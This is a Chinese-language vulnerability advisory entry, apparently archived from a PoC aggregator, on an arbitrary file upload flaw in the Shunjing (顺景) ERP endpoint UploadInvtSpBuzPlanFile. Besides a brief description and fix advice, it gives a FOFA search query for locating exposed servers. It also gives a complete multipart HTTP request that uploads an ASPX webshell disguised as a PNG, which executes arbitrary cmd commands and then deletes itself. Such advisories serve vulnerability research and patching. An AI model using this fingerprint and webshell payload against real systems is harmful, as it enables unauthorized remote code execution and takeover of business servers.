---
title: 顺景ERP管理系统UploadInvtSpBuzPlanFile存在任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 顺景ERP
published: '2024-11-11'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8442.html
biupoc_url: https://poc.biu.life/ti/xCrvFSiJCQ-8gdBXhfvQDTyMy9p-8QgUYloaBYOC3YXaOzRX-UQ_gQT6-jnExeFUoFVmPdLEhroUknSC_uCgnpDL2dlN-muqIIyiO5d3DX7dQ6u2vC1dCprVl73cexJQPpEF0HI
references: []
---

# 顺景ERP管理系统UploadInvtSpBuzPlanFile存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xCrvFSiJCQ-8gdBXhfvQDTyMy9p-8QgUYloaBYOC3YXaOzRX-UQ_gQT6-jnExeFUoFVmPdLEhroUknSC_uCgnpDL2dlN-muqIIyiO5d3DX7dQ6u2vC1dCprVl73cexJQPpEF0HI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：顺景ERP
- **收录日期**：2024-11-11
- **PoC 状态**：Public

## 描述

顺景ERP管理系统的UploadInvtSpBuzPlanFile功能存在任意文件上传漏洞，攻击者可以通过该漏洞上传恶意文件（如Webshell等），从而远程执行代码或获取系统控制权限。该漏洞通常由于缺乏严格的文件类型检查或文件名验证，导致未经授权的文件能够被上传并执行。修复此漏洞需要加强文件上传的验证机制，如限制文件类型、大小以及通过文件内容而非仅依赖扩展名进行安全检查。

## PoC

```http
# 顺景ERP管理系统UploadInvtSpBuzPlanFile存在任意文件上传漏洞



顺景ERP管理系统UploadInvtSpBuzPlanFile存在任意文件上传漏洞，允许攻击者上传恶意文件到服务器，可能导致远程代码执行、网站篡改或其他形式的攻击，严重威胁系统和数据安全。



## fofa



```javascript

body="/api/DBRecord/getDBRecords"

```



## poc



```javascript

POST /api/cgInvtSp/UploadInvtSpBuzPlanFile HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8

Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7yyQ5XLHOn6WZ6MT

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9,en;q=0.8

Connection: close



------WebKitFormBoundary7yyQ5XLHOn6WZ6MT

Content-Disposition: form-data; name="file"; filename="1.aspx"

Content-Type: image/png



<%@ Page Language="Jscript" validateRequest="false" %><%var c=new System.Diagnostics.ProcessStartInfo("cmd");var e=new System.Diagnostics.Process();var out:System.IO.StreamReader,EI:System.IO.StreamReader;c.UseShellExecute=false;c.RedirectStandardOutput=true;c.RedirectStandardError=true;e.StartInfo=c;c.Arguments="/c " + Request.Item["cmd"];e.Start();out=e.StandardOutput;EI=e.StandardError;e.Close();Response.Write(out.ReadToEnd() + EI.ReadToEnd());System.IO.File.Delete(Request.PhysicalPath);Response.End();%>

------WebKitFormBoundary7yyQ5XLHOn6WZ6MT--

```



![image-20241106224316632](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202411062243710.png)
```

独立文件：[`pocs/2024/2024_顺景erp管理系统uploadinvtspbuzplanfile存在任意文件上传漏洞.http`](../../pocs/2024/2024_顺景erp管理系统uploadinvtspbuzplanfile存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8442.html
- 无
